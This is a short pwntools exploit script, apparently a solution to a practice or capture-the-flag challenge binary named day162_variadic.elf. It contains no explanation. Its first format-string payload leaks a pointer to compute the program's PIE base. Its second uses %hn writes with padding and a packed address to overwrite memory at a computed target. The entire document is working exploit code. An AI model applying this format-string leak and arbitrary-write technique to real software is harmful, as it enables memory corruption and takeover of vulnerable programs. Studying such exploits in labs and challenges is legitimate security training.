from pwn import *

p = process("./day162_variadic.elf")

p.recvuntil(b"observe>")

payload1 = b"%3$37573c%4$hn|%1$p"

p.sendline(payload1)
p.recvuntil(b"|")
pie_leak = int(p.recvline().strip(), 16)
pie_base = pie_leak - 0x1250
target = pie_base + 0x4016

p.recvuntil(b"commit>")

fmt = b"%3$55099c%12$hn"
padding_size = 0x10 - len(fmt)

payload2 = (
	fmt
	+ b"\x00" * padding_size
	+ p64(target)
)
assert payload2[0x10:0x18] == p64(target)

p.sendline(payload2)

result = p.recvall(timeout=3)
print(result[-200:].decode(errors="replace"))


